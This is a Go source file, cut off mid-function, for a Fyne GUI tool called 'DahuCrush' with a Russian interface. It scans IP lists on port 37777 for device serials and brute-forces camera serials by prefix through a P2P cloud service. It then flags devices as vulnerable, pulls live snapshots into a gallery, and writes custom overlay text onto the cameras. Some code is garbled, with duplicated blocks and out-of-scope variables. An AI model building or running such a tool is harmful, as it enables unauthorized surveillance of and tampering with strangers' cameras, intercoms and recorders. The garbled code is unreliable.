package main

import (
	"context"
	"fmt"
	"fyne.io/fyne/v2"
	"fyne.io/fyne/v2/app"
	"fyne.io/fyne/v2/canvas"
	"fyne.io/fyne/v2/container"
	"fyne.io/fyne/v2/dialog"
	"fyne.io/fyne/v2/layout"
	"fyne.io/fyne/v2/storage"
	"fyne.io/fyne/v2/theme"
	"fyne.io/fyne/v2/widget"
	"image"
	"image/png"
	"image/color"
	"io"
	"net"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

type CameraTextConfig struct {
    Channel string
    Lines   []string
}

var (
	appBackground   color.Color = color.NRGBA{R: 20, G: 20, B: 25, A: 255}
	gradientColor   color.Color = color.NRGBA{R: 35, G: 75, B: 125, A: 255}
	gradientEnabled             = true
)

var (
    cameraChannelText = "Oskoma"
    cameraCustomLines = []string{
        "kitchen",
        "this room good",
    }
)

func main() {
	myApp := app.New()
	prefs := myApp.Preferences()
cameraChannelText = prefs.StringWithFallback("camera_channel", "DahuCrush")

cameraCustomLines = nil
for i := 0; i < 5; i++ {
    line := prefs.StringWithFallback(
        fmt.Sprintf("camera_custom_%d", i),
        "",
    )
    if line != "" {
        cameraCustomLines = append(cameraCustomLines, line)
    }
}
	appBackground = color.NRGBA{
    R: uint8(prefs.IntWithFallback("bg_r", 20)),
    G: uint8(prefs.IntWithFallback("bg_g", 20)),
    B: uint8(prefs.IntWithFallback("bg_b", 25)),
    A: 255,
}

gradientColor = color.NRGBA{
    R: uint8(prefs.IntWithFallback("gr_r", 35)),
    G: uint8(prefs.IntWithFallback("gr_g", 75)),
    B: uint8(prefs.IntWithFallback("gr_b", 125)),
    A: 255,
}

gradientEnabled = prefs.BoolWithFallback("gradient_enabled", true)
	myApp.Settings().SetTheme(theme.DarkTheme())
	myWindow := myApp.NewWindow("Android IronScan GUI")

	var currentContent fyne.CanvasObject
	setPage := func(content fyne.CanvasObject) {
		currentContent = content
		myWindow.SetContent(withGradientBg(content))
	}

	var showMenu func()
	titleLabel := widget.NewLabelWithStyle("Скан префиксов из айпи", fyne.TextAlignCenter, fyne.TextStyle{Bold: true})
	statusLabel := widget.NewLabel("Настройки сканера")

	threadsEntry := widget.NewEntry()
	threadsEntry.SetText("50")
	threadsEntry.SetPlaceHolder("Максимум 1000")

	portEntry := widget.NewEntry()
	portEntry.SetText("37777")
	portEntry.SetPlaceHolder("Один порт (например: 37777, 8000)")

	filterEntry := widget.NewEntry()
	filterEntry.SetText("PAG, PAZ, PAJ")
	filterEntry.SetPlaceHolder("Пусто = все")

	logContent := widget.NewMultiLineEntry()
	logContent.SetPlaceHolder("Логи")
	logContent.Disable()

	backToMenuBtn1 := widget.NewButton("Назад в меню", func() {
		showMenu()
	})

	var ruleEntry *widget.Button
	ruleEntry = widget.NewButton("Нет", func() {
		if ruleEntry.Text == "Да" {
			ruleEntry.SetText("Нет")
		} else {
			ruleEntry.SetText("Да")
		}
	})

	// ПЕРЕМЕННАЯ ДЛЯ ХРАНЕНИЯ ВЫБРАННОГО ФАЙЛА В РЕЖИМЕ IP-СКАНА
	var selectedIPFile fyne.URIReadCloser
	var isIPScanning bool
	var cancelIPScan context.CancelFunc

	var isCloudScanning bool
	var cancelCloudScan context.CancelFunc
	btnChooseIPFile := widget.NewButton("Выбрать файл с IP", func() {
		fileDialog := dialog.NewFileOpen(func(reader fyne.URIReadCloser, err error) {
			if err != nil {
				statusLabel.SetText("Ошибка выбора файла: " + err.Error())
				return
			}
			if reader == nil {
				statusLabel.SetText("Выбор файла отменен")
				return
			}
			selectedIPFile = reader
			statusLabel.SetText("Выбран файл: " + reader.URI().Name())
			logContent.SetText("Файл целей успешно загружен.\n")
		}, myWindow)
		fileDialog.SetFilter(storage.NewExtensionFileFilter([]string{".txt"}))
		fileDialog.Show()
	})

	var btnStartIPScan *widget.Button
	btnStartIPScan = widget.NewButton("Запуск Сканирования", nil)
	btnStartIPScan.OnTapped = func() {
		// 1. Если сканирование уже идет — отменяем его
		if isIPScanning {
			if cancelIPScan != nil {
				cancelIPScan()
			}
			statusLabel.SetText("Остановка сканирования...")
			appendLog(logContent, "Запрос на отмену отправлен. Ожидание завершения воркеров...")
			return
		}

		if selectedIPFile == nil {
			statusLabel.SetText("Сначала выберите файл с IP!")
			return
		}

		// Блокируем кнопку на время чтения и парсинга файла
		btnStartIPScan.Disable()
		statusLabel.SetText("Обработка файла...")
		logContent.SetText("Инициализация сканирования по файлу.\n")

		go func(r fyne.URIReadCloser) {
			defer r.Close()

			appendLog(logContent, "Чтение сырых данных из файла.")
			data, err := io.ReadAll(r)
			if err != nil {
				fyne.Do(func() {
					statusLabel.SetText("Не удалось прочитать файл")
					btnStartIPScan.Enable()
				})
				appendLog(logContent, "Ошибка io.ReadAll: "+err.Error())
				return
			}

			concurrency, err := strconv.Atoi(strings.TrimSpace(threadsEntry.Text))
			if err != nil || concurrency < 1 {
				concurrency = 50
			} else if concurrency > 1000 {
				concurrency = 1000
			}

			basePort, err := strconv.Atoi(strings.TrimSpace(portEntry.Text))
			if err != nil || basePort <= 0 || basePort > 65535 {
				basePort = 37777
			}

			var allowedModels []string
			filterText := strings.TrimSpace(filterEntry.Text)
			if filterText != "" {
				for _, p := range strings.Split(filterText, ",") {
					if cleanPart := strings.TrimSpace(p); cleanPart != "" {
						allowedModels = append(allowedModels, strings.ToUpper(cleanPart))
					}
				}
			}

			cleanText := strings.ReplaceAll(string(data), "\r", "")
			lines := strings.Split(cleanText, "\n")
			var finalTargets []string
			appendLog(logContent, "Запуск парсинга.")

			for i, line := range lines {
				line = strings.TrimSpace(line)
				if line == "" || strings.HasPrefix(line, "#") {
					continue
				}
				parsedLines := ParseTarget(line)
				if len(parsedLines) == 0 {
					appendLog(logContent, fmt.Sprintf("Строка %d пропущена парсером: %s", i+1, line))
					continue
				}
				for _, parsed := range parsedLines {
					parsed = strings.TrimSpace(parsed)
					if parsed == "" {
						continue
					}
					if _, _, err := net.SplitHostPort(parsed); err == nil {
						finalTargets = append(finalTargets, parsed)
					} else {
						finalTargets = append(finalTargets, net.JoinHostPort(parsed, strconv.Itoa(basePort)))
					}
				}
			}

			appendLog(logContent, fmt.Sprintf("Найдено: %d", len(finalTargets)))
			if len(finalTargets) == 0 {
				fyne.Do(func() {
					statusLabel.SetText("Валидные IP не найдены")
					btnStartIPScan.Enable()
				})
				appendLog(logContent, "Список файла пуст.")
				return
			}

			// Открываем диалог сохранения строго в главном потоке UI
			fyne.Do(func() {
				btnStartIPScan.Enable()
				saveDialog := dialog.NewFileSave(func(outFile fyne.URIWriteCloser, err error) {
					if err != nil {
						statusLabel.SetText("Ошибка создания файла: " + err.Error())
						return
					}
					if outFile == nil {
						statusLabel.SetText("Сохранение результатов отменено")
						return
					}

					// ТОЛЬКО ЗДЕСЬ включаем режим сканирования и меняем кнопку на "Остановить"!
					isIPScanning = true
					btnStartIPScan.SetText("Остановить Сканирование")

					var ctx context.Context
					ctx, cancelIPScan = context.WithCancel(context.Background())

					appendLog(logContent, "Выходной файл подтвержден.")
					statusLabel.SetText(fmt.Sprintf("Сканирование %d целей...", len(finalTargets)))

					go func(out fyne.URIWriteCloser) {
						var successCount uint64 = 0

						defer func() {
							out.Close()
							fyne.Do(func() {
								isIPScanning = false
								btnStartIPScan.SetText("Запуск Сканирования")
							})
						}()

						opts := Options{
							Targets:     finalTargets,
							Port:        basePort,
							Timeout:     2 * time.Second,
							Concurrency: concurrency,
							Retries:     1,
							Seed:        0,
						}

						LogHook = func(checked, success, total uint64) {
							var percentage float64
							if total > 0 {
								percentage = (float64(checked) / float64(total)) * 100
							}
							fyne.Do(func() {
								statusLabel.SetText(fmt.Sprintf("Прогресс: %.2f%% (%d / %d) | Найдено: %d",
									percentage, checked, total, success))
							})
						}

						scanErr := Run(ctx, opts, func(res Result) {
							if res.Ok() {
								if len(allowedModels) > 0 {
									matched := false
									serialUpper := strings.ToUpper(res.Serial)
									for _, allowed := range allowedModels {
										if strings.Contains(serialUpper, allowed) {
											matched = true
											break
										}
									}
									if !matched {
										return
									}
								}

								finalSerial := res.Serial
								if ruleEntry.Text == "Нет" && len(finalSerial) > 10 {
									finalSerial = finalSerial[:10]
								}

								atomic.AddUint64(&successCount, 1)

								foundMsg := fmt.Sprintf("[FOUND] %s -> %s (%s)", res.Target, finalSerial, res.Model)
								appendLog(logContent, foundMsg)

								lineData := fmt.Sprintf("%s\n", finalSerial)
								if _, writeErr := out.Write([]byte(lineData)); writeErr != nil {
									appendLog(logContent, "Ошибка записи на диск: "+writeErr.Error())
								}
							}
						})

						fyne.Do(func() {
							if ctx.Err() == context.Canceled {
								statusLabel.SetText("Сканирование остановлено")
								appendLog(logContent, "Сканирование принудительно прервано.")
							} else if scanErr != nil {
								statusLabel.SetText("Ошибка работы: " + scanErr.Error())
								appendLog(logContent, "Сканер аварийно завершился: "+scanErr.Error())
							} else {
								finalSuccess := atomic.LoadUint64(&successCount)
								statusLabel.SetText(fmt.Sprintf("Найдено устройств: %d", finalSuccess))
								appendLog(logContent, fmt.Sprintf("Сканирование полностью завершено. Найдено: %d", finalSuccess))
							}
						})
					}(outFile)
				}, myWindow)

				saveDialog.SetFileName("prefixes.txt")
				saveDialog.Show()
			})
		}(selectedIPFile)
	}

	// Добавили кнопку выбора файла прямо в форму настроек
	settingsForm := widget.NewForm(
		widget.NewFormItem("Исходный файл с IP:", btnChooseIPFile),
		widget.NewFormItem("Потоки (Threads):", threadsEntry),
		widget.NewFormItem("Порт по умолчанию:", portEntry),
		widget.NewFormItem("Фильтр моделей:", filterEntry),
		widget.NewFormItem("Добавлять серийники?:", ruleEntry),
	)

	scanContent := container.NewVBox(
		titleLabel,
		settingsForm,
		btnStartIPScan,
		statusLabel,
		logContent,
		backToMenuBtn1,
	)
	crashTitle := widget.NewLabelWithStyle("Круш камер", fyne.TextAlignCenter, fyne.TextStyle{Bold: true})
	crashStatus := widget.NewLabel("Ожидание ввода параметров...")

	cloudWorkersEntry := widget.NewEntry()
	cloudWorkersEntry.SetText("200")
	cloudWorkersEntry.SetPlaceHolder("Потоки (UDP сокеты)")

	cloudRpsEntry := widget.NewEntry()
	cloudRpsEntry.SetText("500")
	cloudRpsEntry.SetPlaceHolder("RPS Лимит запросов в сек")

	crashLog := widget.NewMultiLineEntry()
	crashLog.SetPlaceHolder("Логи")
	crashLog.Disable()
snapshotGallery := container.NewGridWithColumns(2)

snapshotScroll := container.NewVScroll(snapshotGallery)
snapshotScroll.SetMinSize(fyne.NewSize(320, 300))

snapshotCount := widget.NewLabel("Камер: 0")

var snapshotMutex sync.Mutex
var snapshotTotal int

addCameraSnapshot := func(res P2PScanResult) {
    if res.Snapshot == nil {
        return
    }

    
fyne.Do(func() {
    snapshotMutex.Lock()
    snapshotTotal++
    count := snapshotTotal
    snapshotMutex.Unlock()

    cameraImage := canvas.NewImageFromImage(res.Snapshot)
    cameraImage.FillMode = canvas.ImageFillContain
    cameraImage.SetMinSize(fyne.NewSize(140, 110))

    serialLabel := widget.NewLabel("SN: " + res.Serial)
    statusLabel := widget.NewLabel("Status: " + res.Status)
    detailsLabel := widget.NewLabel(res.Details)
    detailsLabel.Wrapping = fyne.TextWrapWord

    // Копирование серийного номера
    copySN := func() {
        myWindow.Clipboard().SetContent(res.Serial)
        appendLog(crashLog, "SN скопирован: "+res.Serial)
    }

    // Сохранение снимка
    savePhoto := func() {
        saveDialog := dialog.NewFileSave(
            func(file fyne.URIWriteCloser, err error) {
                if err != nil {
                    dialog.ShowError(err, myWindow)
                    return
                }

                if file == nil {
                    return
                }

                encodeErr := png.Encode(file, res.Snapshot)
                closeErr := file.Close()

                if encodeErr != nil {
                    dialog.ShowError(encodeErr, myWindow)
                    return
                }

                if closeErr != nil {
                    dialog.ShowError(closeErr, myWindow)
                    return
                }

                appendLog(crashLog, "Фото сохранено: "+res.Serial)
            },
            myWindow,
        )

        saveDialog.SetFileName(res.Serial + ".png")
        saveDialog.Show()
    }

    // Увеличенное изображение
    cameraButton := widget.NewButton("Открыть фото", func() {
        largeImage := canvas.NewImageFromImage(res.Snapshot)
        largeImage.FillMode = canvas.ImageFillContain
        largeImage.SetMinSize(fyne.NewSize(400, 300))

        // Кнопки в увеличенном окне
        copyButton := widget.NewButton("Копировать SN", copySN)
        saveButton := widget.NewButton("Сохранить фото", savePhoto)

        actions := container.NewGridWithColumns(
            2,
            copyButton,
            saveButton,
        )

        content := container.NewVBox(
            container.NewCenter(largeImage),
            widget.NewSeparator(),
            widget.NewLabel("SN: "+res.Serial),
            widget.NewLabel("Status: "+res.Status),
            actions,
        )

        dialog.ShowCustom(
            "Camera snapshot",
            "Закрыть",
            content,
            myWindow,
        )
    })

    // Кнопки непосредственно в карточке
    copyButton := widget.NewButton("Копировать SN", copySN)
    saveButton := widget.NewButton("Сохранить фото", savePhoto)

    actionButtons := container.NewGridWithColumns(
        2,
        copyButton,
        saveButton,
    )

    deviceType := getCameraType(res.Serial)

    card := widget.NewCard(
        deviceType+" "+strconv.Itoa(count),
        res.Serial,
        container.NewVBox(
            cameraImage,
            serialLabel,
            statusLabel,
            detailsLabel,
            actionButtons,
            cameraButton,
        ),
    )

    snapshotGallery.Add(card)
    snapshotCount.SetText(fmt.Sprintf("Камер: %d", count))
    snapshotGallery.Refresh()
})

cameraButton.SetIcon(nil)
cameraButton.Importance = widget.LowImportance

imageContainer := container.NewStack(
    cameraImage,
    cameraButton,
)
        deviceType := getCameraType(res.Serial)

card := widget.NewCard(
    deviceType+" "+strconv.Itoa(count),
    res.Serial,
    container.NewVBox(
        imageContainer,
        serialLabel,
        statusLabel,
        detailsLabel,
    ),
)

        snapshotGallery.Add(card)
        snapshotCount.SetText(fmt.Sprintf("Камер: %d", count))
        snapshotGallery.Refresh()
    })
}

btnClearGallery := widget.NewButton("Очистить галерею", func() {
    snapshotMutex.Lock()
    snapshotTotal = 0
    snapshotMutex.Unlock()

    snapshotGallery.Objects = nil
    snapshotGallery.Refresh()

    snapshotCount.SetText("Камер: 0")
})
	var selectedCloudFile fyne.URIReadCloser

	btnChooseCloudFile := widget.NewButton("Выбрать файл", func() {
		fileDialog := dialog.NewFileOpen(func(reader fyne.URIReadCloser, err error) {
			if err != nil {
				crashStatus.SetText("Ошибка выбора файла: " + err.Error())
				return
			}
			if reader == nil {
				crashStatus.SetText("Выбор файла отменен")
				return
			}
			selectedCloudFile = reader
			crashStatus.SetText("Выбран файл: " + reader.URI().Name())
		}, myWindow)
		fileDialog.SetFilter(storage.NewExtensionFileFilter([]string{".txt"}))
		fileDialog.Show()
	})
var fixCam *widget.Button
fixCam = widget.NewButton("Да", func() {
    if fixCam.Text == "Да" {
        fixCam.SetText("Нет")
    } else {
        fixCam.SetText("Да")
    }
})
	var textCam *widget.Button
textCam = widget.NewButton("Да", func() {
    if textCam.Text == "Да" {
        textCam.SetText("Нет")
    } else {
        textCam.SetText("Да")
    }
})
	var snapCam *widget.Button
snapCam = widget.NewButton("Да", func() {
    if snapCam.Text == "Да" {
        snapCam.SetText("Нет")
    } else {
        snapCam.SetText("Да")
    }
})
	var btnStartCloudScan *widget.Button
	btnStartCloudScan = widget.NewButton("Запустить Скан", nil)
	btnStartCloudScan.OnTapped = func() {
		// Если сканирование уже запущено — отменяем контекст и выходим
		if isCloudScanning {
			if cancelCloudScan != nil {
				cancelCloudScan()
			}
			crashStatus.SetText("Остановка сканирования")
			appendLog(crashLog, "Запрос на отмену отправлен.")
			return
		}

		if selectedCloudFile == nil {
			crashStatus.SetText("Сначала выберите исходный файл!")
			return
		}

		workers, err := strconv.Atoi(strings.TrimSpace(cloudWorkersEntry.Text))
		if err != nil || workers < 1 {
			workers = 50
		}

		rps, err := strconv.Atoi(strings.TrimSpace(cloudRpsEntry.Text))
		if err != nil || rps < 1 {
			rps = 100
		}

		defer selectedCloudFile.Close()
		fileData, err := io.ReadAll(selectedCloudFile)
		if err != nil {
			crashStatus.SetText("Не удалось прочитать исходный файл: " + err.Error())
			return
		}

		cleanText := strings.ReplaceAll(string(fileData), "\r", "")
		lines := strings.Split(cleanText, "\n")
		var sampleSerial string
		var totalValidLines int
		for _, line := range lines {
			line = strings.TrimSpace(line)
			if line != "" && !strings.HasPrefix(line, "#") {
				totalValidLines++
				if sampleSerial == "" {
					sampleSerial = line
				}
			}
		}
		if totalValidLines == 0 {
			crashStatus.SetText("Выбранный файл пуст!")
			return
		}

		// Переключаем интерфейс в режим "Активного сканирования"
		isCloudScanning = true
		btnStartCloudScan.SetText("Остановить Скан")

		isFileWithSerials := len(sampleSerial) >= 13
		if isFileWithSerials {
			getSnapshots := snapCam.Text == "Да"
            isFixCam := fixCam.Text == "Да"
            isTextCam := textCam.Text == "Да"
			defaultP2PFile := fmt.Sprintf("crushed.txt")
			saveP2PDialog := dialog.NewFileSave(func(outFile fyne.URIWriteCloser, err error) {
				if err != nil {
					crashStatus.SetText("Ошибка: " + err.Error())
					isCloudScanning = false
					btnStartCloudScan.SetText("Запустить Скан")
					return
				}
				if outFile == nil {
					crashStatus.SetText("Сохранение отменено")
					isCloudScanning = false
					btnStartCloudScan.SetText("Запустить Скан")
					return
				}

				crashStatus.SetText("Крушим камеры")
				crashLog.SetText("Файл имеет серийники\n")
				connTimeout := 6 * time.Second
				moduleChan := make(chan P2PScanResult, 100)

				// Инициализация отменяемого контекста
				var ctx context.Context
				ctx, cancelCloudScan = context.WithCancel(context.Background())

				go func(fileContent string, out io.WriteCloser) {
					defer func() {
						out.Close()
						isCloudScanning = false
						btnStartCloudScan.SetText("Запустить Скан")
					}()

					reader := strings.NewReader(fileContent)
					cameraConfig := CameraTextConfig{
						Channel: cameraChannelText,
						Lines:   append([]string(nil), cameraCustomLines...),
					}
					err := StartP2PModuleScan(ctx, reader, workers, connTimeout, moduleChan, getSnapshots, isFixCam, isTextCam, cameraConfig)
					if err != nil {
						crashStatus.SetText("Ошибка модуля!")
						appendLog(crashLog, "Прервано: "+err.Error())
						return
					}

					vulnerableCount := 0
					var currentIdx int64 = 0
					for res := range moduleChan {
						idx := atomic.AddInt64(&currentIdx, 1)
						if res.Snapshot != nil {
							addCameraSnapshot(res)
						}
						if res.Vulnerable {
							vulnerableCount++
							statusText := fmt.Sprintf("[%s] Serial: %s | %s", res.Status, res.Serial, res.Details)
							appendLog(crashLog, statusText)
							saveLine := fmt.Sprintf("%s;%s;%s\n", res.Serial, res.Status, res.Details)
							_, _ = out.Write([]byte(saveLine))
						}
						if idx%10 == 0 || int(idx) == totalValidLines {
							pct := (float64(idx) / float64(totalValidLines)) * 100
							vCount := vulnerableCount
							fyne.Do(func() {
								crashStatus.SetText(fmt.Sprintf("Прогресс: %.2f%% (%d / %d) | Найдено: %d",
									pct, idx, totalValidLines, vCount))
							})
						}
					}

					if ctx.Err() == context.Canceled {
						crashStatus.SetText("Остановлено пользователем")
						appendLog(crashLog, "Проверка принудительно прервана.")
					} else {
						crashStatus.SetText("P2P Скан завершен!")
						appendLog(crashLog, fmt.Sprintf("Проверка окончена. Сохранено: %d.", vulnerableCount))
					}
				}(cleanText, outFile)
			}, myWindow)
			saveP2PDialog.SetFileName(defaultP2PFile)
			saveP2PDialog.Show()
		} else {
			if len(sampleSerial) != 10 {
				crashStatus.SetText("Для скана префикса должен быть 10 символов!")
				isCloudScanning = false
				btnStartCloudScan.SetText("Запустить Скан")
				return
			}
			defaultCloudFile := fmt.Sprintf("serials.txt")
			saveCloudDialog := dialog.NewFileSave(func(outFile fyne.URIWriteCloser, err error) {
				if err != nil || outFile == nil {
					crashStatus.SetText("Сканирование отменено")
					isCloudScanning = false
					btnStartCloudScan.SetText("Запустить Скан")
					return
				}

				crashStatus.SetText("Сканирование запущено...")
				crashLog.SetText("Выходной файл создан\n")

				// Инициализация отменяемого контекста
				var ctx context.Context
				ctx, cancelCloudScan = context.WithCancel(context.Background())

				go func(out io.WriteCloser) {
					defer func() {
						out.Close()
						isCloudScanning = false
						btnStartCloudScan.SetText("Запустить Скан")
					}()

					stats, err := ScanCloudPrefix(ctx, sampleSerial, workers, rps, func(realSerial string) {
						appendLog(crashLog, fmt.Sprintf("Найдена камера: %s", realSerial))
						_, _ = out.Write([]byte(realSerial + "\n"))
					}, func(checked, success, total uint64) {
						var percentage float64
						if total > 0 {
							percentage = (float64(checked) / float64(total)) * 100
						}
						crashStatus.SetText(fmt.Sprintf("Прогресс: %.2f%% (%d / %d) | Найдено: %d",
							percentage,
							checked,
							total,
							success,
						))
					})

					if ctx.Err() == context.Canceled {
						crashStatus.SetText("Сканирование прервано")
						appendLog(crashLog, "Сканирование принудительно остановлено.")
					} else if err != nil {
						crashStatus.SetText("Ошибка запуска сканера!")
						appendLog(crashLog, "Прервано: "+err.Error())
					} else {
						crashStatus.SetText("Готово!")
						appendLog(crashLog, fmt.Sprintf("Проверено: %d, Живых: %d", stats.TotalSent, stats.TotalHits))
					}
				}(outFile)
			}, myWindow)
			saveCloudDialog.SetFileName(defaultCloudFile)
			saveCloudDialog.Show()
		}
	}
	cloudForm := widget.NewForm(
		widget.NewFormItem("Воркеры (Сокеты):", cloudWorkersEntry),
		widget.NewFormItem("Лимит RPS:", cloudRpsEntry),
		widget.NewFormItem("Фикс каму?:", fixCam),
		widget.NewFormItem("Снапы?:", snapCam),
		widget.NewFormItem("Кастомний текст?:", textCam),
		widget.NewFormItem("Исходный файл:", btnChooseCloudFile),
	)
	backToMenuBtn2 := widget.NewButton("Назад в меню", func() {
    showMenu()
})
	crashContent := container.NewBorder(
    container.NewVBox(
        crashTitle,
        cloudForm,
        btnStartCloudScan,
        crashStatus,
        widget.NewSeparator(),
        crashLog,
        backToMenuBtn2,
    ),
    container.NewVBox(
        widget.NewSeparator(),
        snapshotCount,
        btnClearGallery,
    ),
    nil,
    nil,
    snapshotScroll,
)
	textEditor := widget.NewMultiLineEntry()
	textEditor.SetPlaceHolder("Введите или вставьте текст...")
	textEditor.Wrapping = fyne.TextWrapWord

	// Новая кнопка для импорта текста из файла
	btnImportText := widget.NewButton("Импортировать файл", func() {
		fileDialog := dialog.NewFileOpen(func(reader fyne.URIReadCloser, err error) {
			if err != nil {
				dialog.ShowError(err, myWindow)
				return
			}
			if reader == nil {
				return
			}
			defer reader.Close() // Обязательно закрываем файл после чтения

			data, readErr := io.ReadAll(reader)
			if readErr != nil {
				dialog.ShowError(readErr, myWindow)
				return
			}

			// Заполняем текстовое поле содержимым файла
			textEditor.SetText(string(data))
		}, myWindow)

		fileDialog.SetFilter(storage.NewExtensionFileFilter([]string{".txt"}))
		fileDialog.Show()
	})

	btnDownloadText := widget.NewButton("Скачать файл", func() {
		saveDialog := dialog.NewFileSave(func(file fyne.URIWriteCloser, err error) {
			if err != nil {
				dialog.ShowError(err, myWindow)
				return
			}
			if file == nil {
				return
			}
			_, writeErr := file.Write([]byte(textEditor.Text))
			closeErr := file.Close()
			if writeErr != nil {
				dialog.ShowError(writeErr, myWindow)
				return
			}
			if closeErr != nil {
				dialog.ShowError(closeErr, myWindow)
				return
			}
		}, myWindow)
		saveDialog.SetFileName("TxtData.txt")
		saveDialog.Show()
	})

	backToMenuBtn3 := widget.NewButton("Назад в меню", func() {
		showMenu()
	})
	
	bottomButtons := container.NewGridWithColumns(3, backToMenuBtn3, btnImportText, btnDownloadText)

	editorContent := container.NewBorder(
		nil,                                
		container.NewPadded(bottomButtons),
		nil,                                
		nil,                                
		container.NewPadded(textEditor),
	)

	settingsTitle := widget.NewLabelWithStyle(
		"Settings",
		fyne.TextAlignCenter,
		fyne.TextStyle{Bold: true},
	)

	var settingsContent fyne.CanvasObject

	// RGB fields for the solid background.
	bgR := widget.NewEntry()
	bgG := widget.NewEntry()
	bgB := widget.NewEntry()
	bgR.SetText("20")
	bgG.SetText("20")
	bgB.SetText("25")

	// RGB fields for the second gradient color.
	grR := widget.NewEntry()
	grG := widget.NewEntry()
	grB := widget.NewEntry()
	grR.SetText("35")
	grG.SetText("75")
	grB.SetText("125")

	refreshCurrentPage := func() {
		if currentContent != nil {
			setPage(currentContent)
		}
	}

	readRGB := func(rEntry, gEntry, bEntry *widget.Entry) (color.Color) {
		values := []int{}
		for _, entry := range []*widget.Entry{rEntry, gEntry, bEntry} {
			v, err := strconv.Atoi(strings.TrimSpace(entry.Text))
			if err != nil || v < 0 || v > 255 {
				return color.NRGBA{
			R: uint8(50),
			G: uint8(50),
			B: uint8(50),
			A: 255,
		}
			}
			values = append(values, v)
		}
		return color.NRGBA{
			R: uint8(values[0]),
			G: uint8(values[1]),
			B: uint8(values[2]),
			A: 255,
		}
	}

	gradientToggle := widget.NewCheck("Включить градиент", func(enabled bool) {
		gradientEnabled = enabled
		refreshCurrentPage()
	})
	gradientToggle.SetChecked(gradientEnabled)

	btnApplyBackgroundRGB := widget.NewButton("Поставить фон", func() {
		c := readRGB(bgR, bgG, bgB)
		appBackground = c
		saveSettings(myApp)
		refreshCurrentPage()
	})

	btnApplyGradientRGB := widget.NewButton("Поставить градиент", func() {
		c := readRGB(grR, grG, grB)
		gradientColor = c
		saveSettings(myApp)
		refreshCurrentPage()
	})
// Camera channel title
channelTextEntry := widget.NewEntry()
channelTextEntry.SetPlaceHolder("Имя макс 32 символа")
channelTextEntry.SetText(cameraChannelText)

// Custom overlay text: one line per entry
customTextEntry := widget.NewMultiLineEntry()
customTextEntry.SetPlaceHolder(
    "Макс 5 линий по 22 символа",
)
customTextEntry.SetText(strings.Join(cameraCustomLines, "\n"))
customTextEntry.Wrapping = fyne.TextWrapWord


btnSaveCameraText := widget.NewButton("Сохранить Текст", func() {
    channel := strings.TrimSpace(channelTextEntry.Text)
    channelRunes := []rune(channel)

    if len(channelRunes) > 32 {
        channel = string(channelRunes[:32])
    }

    lines := strings.Split(
        strings.ReplaceAll(customTextEntry.Text, "\r", ""),
        "\n",
    )

    if len(lines) > 5 {
        lines = lines[:5]
    }

    for i, line := range lines {
        line = strings.TrimSpace(line)
        runes := []rune(line)

        if len(runes) > 22 {
            line = string(runes[:22])
        }

        lines[i] = line
    }

    // Update fields
    channelTextEntry.SetText(channel)
    customTextEntry.SetText(strings.Join(lines, "\n"))

    prefs := myApp.Preferences()
    prefs.SetString("camera_channel", channel)

    // Clear old custom lines
    for i := 0; i < 5; i++ {
        prefs.SetString(fmt.Sprintf("camera_custom_%d", i), "")
    }

    // Save new custom lines
    for i, line := range lines {
        prefs.SetString(
            fmt.Sprintf("camera_custom_%d", i),
            line,
        )
    }

    cameraChannelText = channel
    cameraCustomLines = lines
})
	btnSettingsBack := widget.NewButton("Назад", func() {
		showMenu()
	})

	settingsContent = container.NewVBox(
		settingsTitle,
		gradientToggle,
		widget.NewLabel("Фон"),
		container.NewGridWithColumns(3, bgR, bgG, bgB),
		btnApplyBackgroundRGB,
		widget.NewSeparator(),
		widget.NewLabel("Градиент"),
		container.NewGridWithColumns(3, grR, grG, grB),
		btnApplyGradientRGB,
		widget.NewSeparator(),
		widget.NewLabel("Имя канала"),
		channelTextEntry,
		widget.NewLabel("Кастомний текст"),
		customTextEntry,
		btnSaveCameraText,
		btnSettingsBack,
	)

	settingsButton := widget.NewButton("", func() {
		setPage(settingsContent)
	})
	settingsButton.SetIcon(theme.SettingsIcon())

	showMenu = func() {
		menuTitle := widget.NewLabelWithStyle(
			"DahuCrush",
			fyne.TextAlignCenter,
			fyne.TextStyle{Bold: true},
		)
		btnCrash := widget.NewButton("1. Круш камер", func() {
			setPage(crashContent)
		})
		btnScan := widget.NewButton("2. Скан префиксов из айпи", func() {
			setPage(scanContent)
		})

		btnTextEditor := widget.NewButton("3. Редактор текста", func() {
			setPage(editorContent)
		})
		menuHeader := container.NewHBox(
			menuTitle,
			layout.NewSpacer(),
			settingsButton,
		)

		menuLayout := container.NewVBox(
			menuHeader,
			layout.NewSpacer(),
			btnCrash,
			btnScan,
			btnTextEditor,
			layout.NewSpacer(),
		)
		setPage(menuLayout)
	}
	showMenu()
	myWindow.Resize(fyne.NewSize(450, 550))
	myWindow.ShowAndRun()
}

func withGradientBg(content fyne.CanvasObject) fyne.CanvasObject {
	if content == nil {
		content = container.NewVBox()
	}

	var background fyne.CanvasObject
	if gradientEnabled {
		img := image.NewRGBA(image.Rect(0, 0, 2, 256))
		start := color.NRGBAModel.Convert(appBackground).(color.NRGBA)
		end := color.NRGBAModel.Convert(gradientColor).(color.NRGBA)

		for y := 0; y < 256; y++ {
			t := float64(y) / 255.0
			r := uint8(float64(start.R)*(1-t) + float64(end.R)*t)
			g := uint8(float64(start.G)*(1-t) + float64(end.G)*t)
			b := uint8(float64(start.B)*(1-t) + float64(end.B)*t)
			a := uint8(float64(start.A)*(1-t) + float64(end.A)*t)
			c := color.NRGBA{R: r, G: g, B: b, A: a}
			img.Set(0, y, c)
            img.Set(1, y, c)
		}

		gradientImage := canvas.NewImageFromImage(img)
		gradientImage.FillMode = canvas.ImageFillStretch
		background = gradientImage
	} else {
		background = canvas.NewRectangle(appBackground)
	}

	return container.NewStack(
		background,
		container.NewPadded(content),
	)
}

func saveSettings(a fyne.App) {
    prefs := a.Preferences()

    bg := color.NRGBAModel.Convert(appBackground).(color.NRGBA)
    gr := color.NRGBAModel.Convert(gradientColor).(color.NRGBA)

    prefs.SetInt("bg_r", int(bg.R))
    prefs.SetInt("bg_g", int(bg.G))
    prefs.SetInt("bg_b", int(bg.B))

    prefs.SetInt("gr_r", int(gr.R))
    prefs.SetInt("gr_g", int(gr.G))
    prefs.SetInt("gr_b", int(gr.B))

    prefs.SetBool("gradient_enabled", gradientEnabled)
}

func getCameraType(serial string) string {
    serial = strings.ToUpper(strings.TrimSpace(serial))

    switch {
    case strings.Contains(serial, "PAZ"):
        return "Регистратор"

    case strings.Contains(serial, "PAJ"):
        return "Домофон"

    case strings.Contains(serial, "PAG"):
        return "Камера/ПВЗ"

    default:
